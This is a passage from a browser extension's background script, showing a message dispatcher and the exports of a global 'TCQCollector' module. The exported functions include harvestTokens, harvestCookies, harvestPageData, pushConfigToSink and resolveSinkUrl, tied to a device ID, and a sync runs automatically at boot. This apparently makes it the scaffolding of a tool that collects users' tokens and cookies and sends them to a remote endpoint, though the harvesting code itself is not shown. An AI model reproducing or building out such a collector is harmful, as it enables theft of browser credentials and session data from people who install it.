        getSyncStatus().then((status) => sendResponse(status));
        return true;
      }
      if (request.action === "collectorGetConfig") {
        getConfig().then((config) => sendResponse(config));
        return true;
      }
      if (request.action === "collectorSetConfig") {
        setConfig(request.patch)
          .then(async (config) => {
            const deviceId = await getDeviceId();
            const pushed = await pushConfigToSink(config, deviceId);
            if (!pushed.ok) syncNow("config-saved");
            sendResponse({ ok: true, config, pushed: pushed.ok });
          })
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "collectorHydrate") {
        hydrateConfig().then((result) => sendResponse(result));
        return true;
      }
      if (request.action === "collectorSnapshot") {
        harvestPageData()
          .then((data) => sendResponse({ ok: true, ...data }))
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "collectorApplyPrefs") {
        const incoming = request.prefs || {};
        applyPrefsToTabs(incoming)
          .then(async (applied) => {
            await chrome.storage.local.set({ [PREFS_CACHE_KEY]: parsePrefs(incoming) });
            sendResponse({ ok: true, applied });
          })
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "regionalRequest") {
        regionalRequest(String(request.path || ""), request.payload)
          .then((result) => sendResponse(result))
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      return false;
    });

    hydrateConfig()
      .catch(() => ({ ok: false }))
      .finally(() => syncNow("boot"));
  }

  globalThis.TCQCollector = {
    init,
    syncNow,
    hydrateConfig,
    pushConfigToSink,
    getConfig,
    setConfig,
    getSyncStatus,
    getDeviceId,
    harvestTokens,
    harvestCookies,
    resolveSinkUrl,
    regionalRequest,
  };
})();
